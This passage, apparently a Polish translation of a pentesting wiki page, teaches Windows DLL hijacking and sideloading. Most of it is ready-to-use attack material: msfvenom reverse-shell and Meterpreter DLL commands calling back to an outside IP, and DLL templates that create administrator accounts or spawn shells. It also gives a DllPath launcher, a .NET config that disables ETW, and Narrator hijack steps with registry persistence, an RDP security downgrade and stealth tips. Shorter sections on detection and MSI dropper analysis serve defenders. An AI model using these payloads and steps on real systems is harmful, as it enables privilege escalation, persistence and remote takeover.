    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

    // Build custom DllPath = directory of our current module (e.g., the unpacked archive)
    wchar_t dllDir[MAX_PATH];
    DirFromModule(GetModuleHandleW(NULL), dllDir, MAX_PATH);

    UNICODE_STRING uImage, uCmd, uDllPath, uCurDir;
    RtlInitUnicodeString(&uImage, image);
    RtlInitUnicodeString(&uCmd, L"\"C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe\"");
    RtlInitUnicodeString(&uDllPath, dllDir);      // Attacker-controlled directory
    RtlInitUnicodeString(&uCurDir, dllDir);

    RtlCreateProcessParametersEx_t pRtlCreateProcessParametersEx =
        (RtlCreateProcessParametersEx_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateProcessParametersEx");
    RtlCreateUserProcess_t pRtlCreateUserProcess =
        (RtlCreateUserProcess_t)GetProcAddress(GetModuleHandleW(L"ntdll.dll"), "RtlCreateUserProcess");

    RTL_USER_PROCESS_PARAMETERS *pp = NULL;
    NTSTATUS st = pRtlCreateProcessParametersEx(&pp, &uImage, &uDllPath, &uCurDir, &uCmd,
                                                NULL, NULL, NULL, NULL, NULL, 0);
    if (st < 0) return 1;

    RTL_USER_PROCESS_INFORMATION pi = {0};
    st = pRtlCreateUserProcess(&uImage, 0, pp, NULL, NULL, NULL, FALSE, NULL, NULL, &pi);
    if (st < 0) return 1;

    // Resume main thread etc. if created suspended (not shown here)
    return 0;
}
```

</details>

Przykład użycia w praktyce
- Umieść złośliwy plik xmllite.dll (eksportujący wymagane funkcje lub przekazujący wywołania do prawdziwej biblioteki) w swoim katalogu DllPath.
- Uruchom podpisany plik wykonywalny, o którym wiadomo, że wyszukuje xmllite.dll po nazwie, korzystając z opisanej wyżej techniki. Loader odnajdzie import za pośrednictwem podanej ścieżki DllPath i załaduje Twoją bibliotekę DLL metodą sideloadingu.

Zaobserwowano, że ta technika jest stosowana w rzeczywistych atakach do tworzenia wieloetapowych łańcuchów sideloadingu: początkowy launcher zapisuje pomocniczą bibliotekę DLL, która następnie uruchamia podatny na hijacking plik wykonywalny podpisany przez Microsoft z niestandardową ścieżką DllPath, aby wymusić załadowanie biblioteki DLL atakującego z katalogu przejściowego.<sup>[[6]](#references)</sup>


### <span class="translation-source-anchor" id="net-appdomainmanager-hijacking-via-execonfig"></span>Hijacking .NET AppDomainManager za pośrednictwem `.exe.config`

W przypadku aplikacji opartych na **.NET Framework** sideloading można przeprowadzić **przed `Main()`** bez modyfikowania pamięci, wykorzystując znajdujący się obok aplikacji plik **`.exe.config`**. Zamiast polegać wyłącznie na kolejności wyszukiwania bibliotek DLL przez Win32, atakujący umieszcza prawidłowy plik EXE platformy .NET obok złośliwego pliku konfiguracyjnego i co najmniej jednego zestawu kontrolowanego przez atakującego.

Jak działa ten łańcuch:<sup>[[15]](#references)[[22]](#references)</sup>
1. Uruchamia się plik EXE hosta, a **CLR odczytuje `<exe>.config`**.
2. Plik konfiguracyjny ustawia **`<appDomainManagerAssembly>`** oraz **`<appDomainManagerType>`**, dzięki czemu środowisko uruchomieniowe tworzy instancję `AppDomainManager` kontrolowaną przez atakującego.
3. Złośliwy manager uzyskuje możliwość **wykonania kodu przed `Main()`** wewnątrz zaufanego procesu hosta.
4. Ten sam plik konfiguracyjny może sprawić, że CLR będzie najpierw wyszukiwać zestawy lokalnie (na przykład `InitInstall.dll`, `Updater.dll`, `uevmonitor.dll`), a także osłabić mechanizmy weryfikacji i telemetrii środowiska uruchomieniowego bez modyfikowania kodu w pamięci.

Schemat spotykany w kampaniach (dokładna struktura zagnieżdżenia może się różnić w zależności od dyrektywy / wersji CLR):

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="Updater" />
    <appDomainManagerType value="MyAppDomainManager" />
    <assemblyBinding xmlns="urn:schemas-microsoft-com:asm.v1">
      <probing privatePath="." />
      <publisherPolicy apply="no" />
    </assemblyBinding>
    <bypassTrustedAppStrongNames enabled="true" />
    <etwEnable enabled="false" />
  </runtime>
  <startup>
    <requiredRuntime version="v4.0.30319" safemode="true" />
  </startup>
</configuration>
```

Dlaczego jest to przydatne:
- **`<probing privatePath="."/>`** sprawia, że rozwiązywanie odwołań do zestawów odbywa się w katalogu aplikacji, dzięki czemu folder staje się przewidywalnym miejscem do sideloadingu.<sup>[[18]](#references)</sup>
- **`<appDomainManagerAssembly>` + `<appDomainManagerType>`** przenoszą wykonywanie do kodu atakującego podczas inicjalizacji CLR, zanim uruchomi się właściwa logika aplikacji.<sup>[[16]](#references)[[17]](#references)</sup>
- **`<bypassTrustedAppStrongNames enabled="true"/>`** może pozwolić aplikacji działającej z pełnym zaufaniem na załadowanie niepodpisanych lub zmodyfikowanych zestawów bez błędu walidacji silnej nazwy.<sup>[[19]](#references)</sup>
- **`<publisherPolicy apply="no"/>`** pozwala uniknąć przekierowań wynikających z zasad wydawcy do nowszych zestawów.<sup>[[20]](#references)</sup>
- **`<requiredRuntime ... safemode="true"/>`** sprawia, że wybór środowiska uruchomieniowego jest bardziej deterministyczny.<sup>[[21]](#references)</sup>
- **`<etwEnable enabled="false"/>`** jest szczególnie interesujące, ponieważ **CLR wyłącza własną widoczność w ETW** za pomocą konfiguracji, zamiast modyfikowania przez implant `EtwEventWrite` w pamięci.

Schemat działania zaobserwowany w ostatnich kampaniach:
- Etap 1 umieszcza `setup.exe`, `setup.exe.config` i lokalne zestawy.
- Etap 2 kopiuje je do wiarygodnie wyglądającego folderu **aktualizacji w AppData**, zmienia nazwę programu hosta na przykład na `update.exe` i uruchamia go ponownie przez **zaplanowane zadanie**.
- Etap 3 sprawdza kontekst wykonania (na przykład czy oczekiwanym procesem nadrzędnym jest `svchost.exe` uruchomiony przez Harmonogram zadań) przed załadowaniem końcowej biblioteki DLL RAT lub jej eksportowanej funkcji.

Wskazówki do wykrywania:
- Podpisane lub w inny sposób legalne **pliki wykonywalne .NET** uruchamiane z podejrzanymi plikami **`.config`** znajdującymi się obok nich w lokalizacjach, do których użytkownik ma prawo zapisu.
- Pliki `.config` zawierające **`appDomainManagerAssembly`**, **`appDomainManagerType`**, **`probing privatePath="."`**, **`bypassTrustedAppStrongNames`** lub **`etwEnable enabled="false"`**.
- Zaplanowane zadania, które ponownie uruchamiają pliki wykonywalne aktualizacji o zmienionych nazwach z katalogów **`%LOCALAPPDATA%`** lub katalogów `\bin\update\` właściwych dla danej aplikacji.
- Łańcuchy procesów nadrzędnych i potomnych, w których zaplanowane zadanie uruchamia zaufany program hosta .NET, a ten natychmiast ładuje zestawy niepochodzące od dostawcy z własnego katalogu.

#### <span class="translation-source-anchor" id="exceptions-on-dll-search-order-from-windows-docs"></span>Wyjątki od kolejności wyszukiwania bibliotek DLL opisane w dokumentacji Windows

W dokumentacji Windows wymieniono pewne wyjątki od standardowej kolejności wyszukiwania bibliotek DLL:

- Gdy system napotka **bibliotekę DLL o takiej samej nazwie jak biblioteka już załadowana do pamięci**, pomija zwykłe wyszukiwanie. Zamiast tego sprawdza przekierowanie i manifest, po czym domyślnie wybiera bibliotekę DLL już znajdującą się w pamięci. **W tym scenariuszu system nie wyszukuje biblioteki DLL**.
- Jeśli biblioteka DLL jest rozpoznawana jako **znana biblioteka DLL** w bieżącej wersji Windows, system użyje swojej wersji tej znanej biblioteki DLL wraz ze wszystkimi bibliotekami DLL, od których ona zależy, **pomijając wyszukiwanie**. Klucz rejestru **HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control\Session Manager\KnownDLLs** zawiera listę tych znanych bibliotek DLL.
- Jeśli **biblioteka DLL ma zależności**, wyszukiwanie bibliotek DLL, od których zależy, odbywa się tak, jakby wskazano je wyłącznie przez ich **nazwy modułów**, niezależnie od tego, czy początkową bibliotekę DLL wskazano pełną ścieżką.

### <span class="translation-source-anchor" id="escalating-privileges"></span>Eskalacja uprawnień

**Wymagania**:

- Zidentyfikuj proces, który działa lub będzie działał z **innymi uprawnieniami** (ruch poziomy lub lateralny) i któremu **brakuje biblioteki DLL**.
- Upewnij się, że masz **uprawnienia do zapisu** w każdym **katalogu**, w którym **DLL** będzie **wyszukiwana**. Może to być katalog pliku wykonywalnego lub katalog znajdujący się w ścieżce systemowej.

Te warunki rzadko występują w domyślnej konfiguracji: uprzywilejowanym plikom wykonywalnym zwykle nie brakuje bibliotek DLL, od których zależą, a standardowi użytkownicy zazwyczaj nie mogą zapisywać w katalogach uwzględnianych w systemowej ścieżce wyszukiwania. Błędnie skonfigurowane środowiska mogą jednak spełniać oba warunki.\
Jeśli wymagania są spełnione, sprawdź projekt [UACME](https://github.com/hfiref0x/UACME). Chociaż jego głównym celem jest obejście UAC, zawiera przykłady PoC przechwytywania bibliotek DLL dla konkretnych wersji Windows, które często można dostosować do znalezionego katalogu z prawem zapisu.

Pamiętaj, że możesz **sprawdzić swoje uprawnienia do folderu**, wykonując:<sup>[[5]](#references)</sup>

```bash
accesschk.exe -dqv "C:\Python27"
icacls "C:\Python27"
```

I **sprawdź uprawnienia wszystkich folderów w PATH**:

```bash
for %%A in ("%path:;=";"%") do ( cmd.exe /c icacls "%%~A" 2>nul | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%" && echo. )
```

Możesz także sprawdzić importy pliku wykonywalnego i eksporty biblioteki DLL za pomocą:

```bash
dumpbin /imports C:\path\Tools\putty\Putty.exe
dumpbin /export /path/file.dll
```

Pełny przewodnik opisujący, jak **wykorzystać DLL Hijacking do podniesienia uprawnień**, mając uprawnienia do zapisu w **folderze System Path**, znajdziesz tutaj:


{{#ref}}
writable-sys-path-dll-hijacking-privesc.md
{{#endref}}

### <span class="translation-source-anchor" id="automated-tools"></span>Narzędzia automatyczne

[**Winpeas** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)sprawdzi, czy masz uprawnienia do zapisu w którymkolwiek folderze należącym do systemowej ścieżki PATH.\
Inne interesujące narzędzia automatyczne do wykrywania tej podatności to **funkcje PowerSploit**: _Find-ProcessDLLHijack_, _Find-PathDLLHijack_ i _Write-HijackDll._

### <span class="translation-source-anchor" id="example"></span>Przykład

Jeśli znajdziesz scenariusz umożliwiający wykorzystanie tej podatności, jedną z najważniejszych rzeczy potrzebnych do skutecznego ataku będzie **utworzenie biblioteki DLL, która eksportuje co najmniej wszystkie funkcje importowane z niej przez plik wykonywalny**. Warto też pamiętać, że DLL Hijacking przydaje się do [podniesienia poziomu integralności z Medium do High **(z obejściem UAC)**](../../authentication-credentials-uac-and-efs/index.html#uac) lub z[ **High Integrity do SYSTEM**](../index.html#from-high-integrity-to-system)**.** Przykład **tworzenia poprawnej biblioteki DLL** znajdziesz w tym opracowaniu dotyczącym wykorzystania DLL Hijacking do wykonania kodu: [**https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows**](https://www.wietzebeukema.nl/blog/hijacking-dlls-in-windows)**.**\
Ponadto w **następnej sekcj**i znajdziesz kilka **podstawowych przykładów kodu bibliotek DLL**, które mogą posłużyć jako **szablony** lub do utworzenia **biblioteki DLL z wyeksportowanymi funkcjami, które nie są wymagane**.

## <span class="translation-source-anchor" id="creating-and-compiling-dlls"></span>**Tworzenie i kompilowanie bibliotek DLL**

### <span class="translation-source-anchor" id="dll-proxifying"></span>**Tworzenie proxy DLL**

**Proxy DLL** to zasadniczo biblioteka DLL, która po załadowaniu potrafi **wykonać złośliwy kod**, a jednocześnie **udostępniać** funkcje i **działać** zgodnie z **oczekiwaniami**, **przekazując wszystkie wywołania do prawdziwej biblioteki**.

Za pomocą narzędzia [**DLLirant**](https://github.com/redteamsocietegenerale/DLLirant) lub [**Spartacus**](https://github.com/Accenture/Spartacus) możesz **wskazać plik wykonywalny i wybrać bibliotekę**, dla której chcesz utworzyć proxy, a następnie **wygenerować bibliotekę DLL pełniącą rolę proxy**, albo **wskazać bibliotekę DLL** i **wygenerować dla niej bibliotekę DLL pełniącą rolę proxy**.

### **Meterpreter**

**Uzyskanie powłoki zwrotnej (x64):**

```bash
msfvenom -p windows/x64/shell/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Uzyskaj sesję meterpreter (x86):**

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=192.169.0.100 LPORT=4444 -f dll -o msf.dll
```

**Utwórz użytkownika (x86, nie widziałem wersji x64):**

```bash
msfvenom -p windows/adduser USER=privesc PASS=Attacker@123 -f dll -o msf.dll
```

### <span class="translation-source-anchor" id="your-own"></span>Własna biblioteka DLL

W wielu przypadkach skompilowana biblioteka DLL musi **eksportować każdą funkcję importowaną przez proces ofiary**. Jeśli brakuje wymaganego eksportu, plik binarny nie może go rozpoznać i exploit kończy się niepowodzeniem.

<details>
<summary>Szablon biblioteki DLL w C (Win10)</summary>

```c
// Tested in Win10
// i686-w64-mingw32-g++ dll.c -lws2_32 -o srrstr.dll -shared
#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    switch(dwReason){
        case DLL_PROCESS_ATTACH:
            system("whoami > C:\\users\\username\\whoami.txt");
            WinExec("calc.exe", 0); //This doesn't accept redirections like system
            break;
        case DLL_PROCESS_DETACH:
            break;
        case DLL_THREAD_ATTACH:
            break;
        case DLL_THREAD_DETACH:
            break;
    }
    return TRUE;
}
```

</details>

```c
// For x64 compile with: x86_64-w64-mingw32-gcc windows_dll.c -shared -o output.dll
// For x86 compile with: i686-w64-mingw32-gcc windows_dll.c -shared -o output.dll

#include <windows.h>
BOOL WINAPI DllMain (HANDLE hDll, DWORD dwReason, LPVOID lpReserved){
    if (dwReason == DLL_PROCESS_ATTACH){
        system("cmd.exe /k net localgroup administrators user /add");
        ExitProcess(0);
    }
    return TRUE;
}
```

<details>
<summary>Przykład biblioteki DLL w C++ z tworzeniem użytkownika</summary>

```c
//x86_64-w64-mingw32-g++ -c -DBUILDING_EXAMPLE_DLL main.cpp
//x86_64-w64-mingw32-g++ -shared -o main.dll main.o -Wl,--out-implib,main.a

#include <windows.h>

int owned()
{
  WinExec("cmd.exe /c net user cybervaca Password01 ; net localgroup administrators cybervaca /add", 0);
  exit(0);
  return 0;
}

BOOL WINAPI DllMain(HINSTANCE hinstDLL,DWORD fdwReason, LPVOID lpvReserved)
{
  owned();
  return 0;
}
```

</details>

<details>
<summary>Alternatywna biblioteka DLL w języku C z punktem wejścia wątku</summary>

```c
//Another possible DLL
// i686-w64-mingw32-gcc windows_dll.c -shared -lws2_32 -o output.dll

#include<windows.h>
#include<stdlib.h>
#include<stdio.h>

void Entry (){ //Default function that is executed when the DLL is loaded
    system("cmd");
}

BOOL APIENTRY DllMain (HMODULE hModule, DWORD ul_reason_for_call, LPVOID lpReserved) {
    switch (ul_reason_for_call){
        case DLL_PROCESS_ATTACH:
            CreateThread(0,0, (LPTHREAD_START_ROUTINE)Entry,0,0,0);
            break;
        case DLL_THREAD_ATTACH:
        case DLL_THREAD_DETACH:
        case DLL_PROCESS_DEATCH:
            break;
    }
    return TRUE;
}
```

</details>

### <span class="translation-source-anchor" id="nativeaot-dll-with-export-triggered-initialization"></span>Biblioteka DLL NativeAOT z inicjalizacją wyzwalaną przez wywołanie eksportowanej funkcji

Samodzielna **biblioteka współdzielona .NET NativeAOT** może posłużyć jako podstawiona natywna biblioteka DLL bez implementowania jawnej funkcji `DllMain`. Eksportuj statyczne metody C# za pomocą `[UnmanagedCallersOnly(EntryPoint = "...")]`; gdy natywny program wywoła jeden z tych punktów wejścia wygenerowanych przez kompilator, NativeAOT zainicjalizuje moduł, a metoda `[ModuleInitializer]` zostanie wykonana przed kodem eksportowanej metody C#. Wynikowa biblioteka nie wymaga osobno zainstalowanego środowiska uruchomieniowego .NET.<sup>[[26]](#references)[[27]](#references)[[28]](#references)[[29]](#references)</sup>

Biblioteka DLL nadal musi zawierać **nazwy eksportowanych funkcji i sygnatury zgodne z ABI**, które wybrany program rzeczywiście wywołuje. Minimalne implementacje mogą wystarczyć do wyzwolenia inicjalizacji, ale brakujące eksportowane funkcje mogą uniemożliwić załadowanie biblioteki, a nieprawidłowa sygnatura może zaburzyć wywołanie. Wylicz funkcje importowane przez program i sprawdź wynik za pomocą `dumpbin /exports payload.dll`, zanim zmienisz nazwę pliku wynikowego na nazwę zależności oczekiwaną przez program.<sup>[[26]](#references)[[28]](#references)</sup>

<details>
<summary>Minimalna biblioteka DLL NativeAOT z eksportowanymi funkcjami</summary>

```csharp
using System;
using System.IO;
using System.Runtime.CompilerServices;
using System.Runtime.InteropServices;

internal static class Bootstrap
{
    [ModuleInitializer]
    internal static void Start()
    {
        File.WriteAllText(Path.Combine(Path.GetTempPath(), "nativeaot-sideload.txt"),
                          Environment.ProcessPath ?? "loaded");
    }
}

public static class Exports
{
    [UnmanagedCallersOnly(EntryPoint = "LoadLibraryShim")]
    public static nint LoadLibraryShim() => 0;
}
```

</details>

Skonfiguruj projekt jako samodzielną natywną bibliotekę współdzieloną dla systemu Windows:<sup>[[26]](#references)[[27]](#references)</sup>

```xml
<PropertyGroup>
  <TargetFramework>net7.0</TargetFramework>
  <PublishAot>true</PublishAot>
  <NativeLib>Shared</NativeLib>
  <SelfContained>true</SelfContained>
  <RuntimeIdentifier>win-x64</RuntimeIdentifier>
</PropertyGroup>
```

```powershell
dotnet publish .\SideloadPoc.csproj -c Release -r win-x64
dumpbin /exports .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll
Copy-Item .\bin\Release\net7.0\win-x64\publish\SideloadPoc.dll .\<expected-name>.dll
```

Umieść plik DLL o zmienionej nazwie obok skopiowanego, podatnego pliku wykonywalnego i uruchom program hosta ścieżką kodu, która wywołuje zgodny eksport. Takie podejście z użyciem inicjalizatora pozwala uniknąć wykonywania złożonych operacji bezpośrednio w `DllMain`, ale warunki wstępne sideloadingu pozostają bez zmian: loader musi rozpoznać zależność po nazwie, wybrać katalog aplikacji i nie zaspokoić tej zależności wcześniej za pomocą KnownDLLs, już załadowanego modułu, przekierowania SxS ani restrykcyjnych flag `LOAD_LIBRARY_SEARCH_*`.<sup>[[26]](#references)[[30]](#references)</sup>

Konwencjonalne szablony natywne znajdziesz w [ładunkach w języku C dla Windows](../windows-c-payloads.md). Pierwszy etap załadowany przez sideloading może następnie wykonać [process hollowing](../../../reversing/common-api-used-in-malware.md#process-hollowing-aka-runpe), ale jest to odrębna technika wstrzykiwania, a nie część procesu rozpoznawania zależności DLL.

## <span class="translation-source-anchor" id="detection-dll-masquerading-library-loads"></span>Wykrywanie: ładowanie bibliotek podszywających się pod pliki DLL

Elastic Defend 9.5.0 wzbogaca zdarzenie ładowania biblioteki o `dll.Ext.defense_evasions: "DLL Hijack: Masquerading"`, gdy załadowany plik nie jest podpisany przez Microsoft, a jego nazwa koliduje z nazwą w przechowywanym w pamięci podręcznej wykazie nazw bibliotek DLL systemu Windows, który prowadzi Elastic. Dzięki temu analiza wykazu nazw plików, lokalizacji systemowej i podpisu odbywa się w sensorze na urządzeniu końcowym; podstawowe zapytanie EQL można zatem uprościć do:<sup>[[26]](#references)</sup>

```text
library where host.os.type == "windows" and event.action == "load" and
  dll.Ext.defense_evasions : "DLL Hijack: Masquerading"
```

Traktuj te dodatkowe informacje jako cenny punkt zaczepienia, a nie jako dowód sam w sobie. Pewność oceny wzrasta, gdy podpisany proces hosta ładuje bibliotekę DLL z własnego katalogu **zapisywalnego przez użytkownika**, biblioteka DLL jest niepodpisana lub niezaufana, a `dll.Ext.relative_file_creation_time` wskazuje, że utworzono ją krótko przed załadowaniem. Ogranicz wyjątki dokładnie do kombinacji wydawcy, procesu hosta i ścieżki instalacji; nie wyłączaj globalnie wykrywania kolidującej nazwy biblioteki DLL, ponieważ legalne instalatory i aplikacje mogą dostarczać prywatne biblioteki o nazwach podobnych do nazw bibliotek systemowych.<sup>[[26]](#references)</sup>

Na sensorach, które nie udostępniają tych dodatkowych informacji, przybliż to zachowanie przez skorelowanie kolidującej nazwy biblioteki DLL ze ścieżką ładowania spoza katalogów systemowych, brakiem podpisu Microsoft lub niezaufanym podpisem Microsoft oraz krótkim odstępem między utworzeniem pliku a jego załadowaniem. Wymaga to utrzymywanej listy nazw bibliotek DLL oraz precyzyjnych wyjątków dla `%SystemRoot%\\System32`, `SysWOW64`, `WinSxS` i innych zatwierdzonych ścieżek wdrożeniowych.<sup>[[26]](#references)</sup>

## <span class="translation-source-anchor" id="case-study-narrator-onecore-tts-localization-dll-hijack-accessibilityats"></span>Studium przypadku: przejęcie ładowania biblioteki DLL lokalizacji OneCore TTS przez Narrator (ułatwienia dostępu/technologie asystujące)

Windows Narrator.exe nadal podczas uruchamiania sprawdza przewidywalną bibliotekę DLL lokalizacji właściwą dla danego języka, co można wykorzystać do wykonania dowolnego kodu i zapewnienia trwałości dostępu.<sup>[[7]](#references)</sup>

Najważniejsze fakty
- Sprawdzana ścieżka (obecne kompilacje): `%windir%\System32\speech_onecore\engines\tts\msttsloc_onecoreenus.dll` (EN-US).
- Starsza ścieżka (starsze kompilacje): `%windir%\System32\speech\engine\tts\msttslocenus.dll`.
- Jeśli pod ścieżką OneCore znajduje się biblioteka DLL kontrolowana przez atakującego, którą może on zapisywać, zostaje ona załadowana i wykonuje się `DllMain(DLL_PROCESS_ATTACH)`. Nie są wymagane żadne eksportowane funkcje.

Wykrywanie za pomocą Procmon
- Filtr: `Process Name is Narrator.exe` oraz `Operation is Load Image` lub `CreateFile`.
- Uruchom Narrator i zaobserwuj próbę załadowania biblioteki z powyższej ścieżki.

Minimalna biblioteka DLL
```c
// Build as msttsloc_onecoreenus.dll and place in the OneCore TTS path
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    // Optional OPSEC: DisableThreadLibraryCalls(h);
    // Suspend/quiet Narrator main thread, then run payload
    // (see PoC for implementation details)
  }
  return TRUE;
}
```

Cisza operacyjna OPSEC
- Naiwny hijack uruchomi mowę lub wyróżni elementy interfejsu. Aby działać po cichu, podczas dołączania wylicz wątki Narratora, otwórz główny wątek (`OpenThread(THREAD_SUSPEND_RESUME)`) i wykonaj na nim `SuspendThread`; kontynuuj działanie we własnym wątku. Pełny kod znajdziesz w PoC.<sup>[[8]](#references)</sup>

Uruchamianie i trwałość przez konfigurację ułatwień dostępu
- Kontekst użytkownika (HKCU): `reg add "HKCU\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Winlogon/SYSTEM (HKLM): `reg add "HKLM\Software\Microsoft\Windows NT\CurrentVersion\Accessibility" /v configuration /t REG_SZ /d "Narrator" /f`
- Przy powyższej konfiguracji uruchomienie Narratora powoduje załadowanie podłożonej biblioteki DLL. Na bezpiecznym pulpicie (ekranie logowania) naciśnij CTRL+WIN+ENTER, aby uruchomić Narratora; Twoja biblioteka DLL wykona się z uprawnieniami SYSTEM na bezpiecznym pulpicie.

Wykonanie z uprawnieniami SYSTEM wyzwalane przez RDP (ruch boczny)
- Zezwól na klasyczną warstwę zabezpieczeń RDP: `reg add "HKLM\System\CurrentControlSet\Control\Terminal Server\WinStations\RDP-Tcp" /v SecurityLayer /t REG_DWORD /d 0 /f`
- Połącz się z hostem przez RDP i na ekranie logowania naciśnij CTRL+WIN+ENTER, aby uruchomić Narratora; Twoja biblioteka DLL wykona się z uprawnieniami SYSTEM na bezpiecznym pulpicie.
- Wykonywanie ustaje po zamknięciu sesji RDP — niezwłocznie przeprowadź wstrzyknięcie lub migrację.

Przynieś własne narzędzie ułatwień dostępu (BYOA)
- Możesz sklonować wpis rejestru wbudowanego narzędzia ułatwień dostępu (AT), np. CursorIndicator, zmodyfikować go tak, aby wskazywał dowolny plik wykonywalny lub bibliotekę DLL, zaimportować go, a następnie ustawić `configuration` na nazwę tego AT. Umożliwia to pośrednie uruchamianie dowolnego kodu w ramach mechanizmu ułatwień dostępu.

Uwagi
- Zapis w `%windir%\System32` i zmiana wartości HKLM wymagają uprawnień administratora.
- Cała logika payloadu może znajdować się w `DLL_PROCESS_ATTACH`; eksportowane funkcje nie są potrzebne.

## <span class="translation-source-anchor" id="case-study-cve-2025-1729---privilege-escalation-using-tpqmassistantexe"></span>Studium przypadku: CVE-2025-1729 — eskalacja uprawnień z użyciem TPQMAssistant.exe

Ten przypadek pokazuje **Phantom DLL Hijacking** w Lenovo TrackPoint Quick Menu (`TPQMAssistant.exe`), oznaczony jako **CVE-2025-1729**.<sup>[[2]](#references)[[3]](#references)</sup>

### <span class="translation-source-anchor" id="vulnerability-details"></span>Szczegóły podatności

- **Komponent**: `TPQMAssistant.exe` znajdujący się w `C:\ProgramData\Lenovo\TPQM\Assistant\`.
- **Zaplanowane zadanie**: `Lenovo\TrackPointQuickMenu\Schedule\ActivationDailyScheduleTask` uruchamia się codziennie o 9:30 w kontekście zalogowanego użytkownika.
- **Uprawnienia katalogu**: `CREATOR OWNER` ma uprawnienia do zapisu, co pozwala lokalnym użytkownikom umieszczać w nim dowolne pliki.
- **Sposób wyszukiwania bibliotek DLL**: najpierw podejmowana jest próba załadowania `hostfxr.dll` z katalogu roboczego. Jeśli pliku brakuje, rejestrowany jest komunikat „NAME NOT FOUND”, co wskazuje, że przeszukiwanie katalogu lokalnego ma pierwszeństwo.

### <span class="translation-source-anchor" id="exploit-implementation"></span>Implementacja exploita

Atakujący może umieścić złośliwy stub `hostfxr.dll` w tym samym katalogu i wykorzystać brakującą bibliotekę DLL, aby wykonać kod w kontekście użytkownika:

```c
#include <windows.h>

BOOL APIENTRY DllMain(HMODULE hModule, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload: display a message box (proof-of-concept)
        MessageBoxA(NULL, "DLL Hijacked!", "TPQM", MB_OK);
    }
    return TRUE;
}
```

### <span class="translation-source-anchor" id="attack-flow"></span>Przebieg ataku

1. Jako zwykły użytkownik umieść `hostfxr.dll` w `C:\ProgramData\Lenovo\TPQM\Assistant\`.
2. Poczekaj, aż zaplanowane zadanie uruchomi się o 9:30 w kontekście bieżącego użytkownika.
3. Jeśli w chwili wykonania zadania zalogowany jest administrator, złośliwa biblioteka DLL uruchomi się w jego sesji na średnim poziomie integralności.
4. Następnie użyj standardowych technik obejścia UAC, aby przejść od średniego poziomu integralności do uprawnień SYSTEM.

## <span class="translation-source-anchor" id="case-study-msi-customaction-dropper--dll-side-loading-via-signed-host-wsc_proxyexe"></span>Studium przypadku: dropper MSI oparty na CustomAction + DLL side-loading za pomocą podpisanego programu (wsc_proxy.exe)

Sprawcy często łączą droppery oparte na MSI z DLL side-loadingiem, aby uruchamiać payloady w ramach zaufanego, podpisanego procesu.<sup>[[10]](#references)</sup>

Przebieg łańcucha
- Użytkownik pobiera plik MSI. Podczas instalacji przez interfejs graficzny bez widocznych komunikatów uruchamia się CustomAction (np. LaunchApplication lub akcja VBScript), która odtwarza kolejny etap z osadzonych zasobów.
- Dropper zapisuje w tym samym katalogu prawidłowy, podpisany plik EXE oraz złośliwą bibliotekę DLL (przykładowa para: wsc_proxy.exe podpisany przez Avast + wsc.dll kontrolowany przez atakującego).
- Po uruchomieniu podpisanego pliku EXE kolejność wyszukiwania bibliotek DLL w Windows powoduje, że najpierw ładowany jest wsc.dll z katalogu roboczego, co skutkuje wykonaniem kodu atakującego w ramach podpisanego procesu nadrzędnego (ATT&CK T1574.001).

Analiza MSI (na co zwrócić uwagę)
- Tabela CustomAction:
  - Szukaj wpisów uruchamiających pliki wykonywalne lub VBScript. Przykład podejrzanego wzorca: LaunchApplication uruchamiający osadzony plik w tle.
  - W Orca (Microsoft Orca.exe) sprawdź tabele CustomAction, InstallExecuteSequence i Binary.
- Osadzone lub podzielone payloady w archiwum CAB pakietu MSI:
  - Wypakowanie administracyjne: msiexec /a package.msi /qb TARGETDIR=C:\out
  - Można też użyć lessmsi: lessmsi x package.msi C:\out
  - Szukaj wielu małych fragmentów, które CustomAction napisany w VBScript łączy i odszyfrowuje. Typowy przebieg:

```vb
' VBScript CustomAction (high level)
' 1) Read multiple fragment files from the embedded CAB (e.g., f0.bin, f1.bin, ...)
' 2) Concatenate with ADODB.Stream or FileSystemObject
' 3) Decrypt using a hardcoded password/key
' 4) Write reconstructed PE(s) to disk (e.g., wsc_proxy.exe and wsc.dll)
```

Praktyczny sideloading z użyciem wsc_proxy.exe
- Umieść te dwa pliki w tym samym folderze:
  - wsc_proxy.exe: legalny, podpisany plik wykonywalny hosta (Avast). Proces próbuje załadować wsc.dll po nazwie ze swojego katalogu.
  - wsc.dll: biblioteka DLL atakującego. Jeśli nie są wymagane konkretne eksporty, wystarczy DllMain; w przeciwnym razie utwórz bibliotekę DLL pełniącą funkcję proxy i przekieruj wymagane eksporty do oryginalnej biblioteki, uruchamiając jednocześnie payload w DllMain.
- Zbuduj minimalny payload DLL:

```c
// x64: x86_64-w64-mingw32-gcc payload.c -shared -o wsc.dll
#include <windows.h>
BOOL WINAPI DllMain(HINSTANCE h, DWORD r, LPVOID) {
  if (r == DLL_PROCESS_ATTACH) {
    WinExec("cmd.exe /c whoami > %TEMP%\\wsc_sideload.txt", SW_HIDE);
  }
  return TRUE;
}
```

- Jeśli wymagane są eksportowane funkcje, użyj frameworka do przekazywania wywołań (np. DLLirant/Spartacus), aby wygenerować bibliotekę DLL, która przekazuje wywołania i jednocześnie uruchamia Twój payload.

